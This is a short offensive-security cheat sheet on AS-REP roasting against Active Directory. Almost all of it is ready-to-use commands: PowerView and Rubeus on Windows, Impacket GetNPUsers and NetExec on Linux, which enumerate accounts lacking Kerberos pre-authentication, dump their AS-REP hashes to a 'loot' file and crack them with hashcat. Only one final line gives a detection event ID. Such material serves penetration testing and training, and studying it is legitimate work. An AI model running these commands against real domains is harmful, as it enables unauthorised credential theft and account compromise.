# AS-REP Roasting

Accounts with the `DONT_REQ_PREAUTH` UserAccountControl flag (`4194304`) do not require Kerberos pre-authentication. Anyone can request an `AS-REP` for them—without knowing any password—and crack the encrypted `enc-part` offline.

---

## Prerequisites
- Target account has `DONT_REQ_PREAUTH` set (`userAccountControl:1.2.840.113556.1.4.803:=4194304`).
- Username list (if unauthenticated) or any domain account (to enumerate via LDAP).

---

## 1. Enumerate & Roast

{% tabs %}
{% tab title="Windows (Rubeus / PowerView)" %}
```powershell
Get-DomainUser -PreauthNotRequired | Select-Object samaccountname
```
```cmd
Rubeus.exe asreproast /format:hashcat /outfile:C:\AD\Tools\loot\asrep.txt
Rubeus.exe asreproast /user:<TARGET_USER> /format:hashcat /outfile:C:\AD\Tools\loot\asrep.txt
```
{% endtab %}
{% tab title="Linux (Impacket / NetExec)" %}
```bash
# Unauthenticated (with username list)
impacket-GetNPUsers <DOMAIN>/ -usersfile valid_users.txt -dc-ip <DC_IP> -format hashcat -outputfile asrep.txt

# Authenticated (auto-queries LDAP)
impacket-GetNPUsers <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request -format hashcat -outputfile asrep.txt

# NetExec
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --asreproast asrep.txt
```
{% endtab %}
{% endtabs %}

---

## 2. Offline Cracking (Hashcat)

```bash
hashcat -m 18200 asrep.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule
```

**Detection:** Event ID `4768` (`Pre-Authentication Type: 0`, `Ticket Encryption Type: 0x17`).

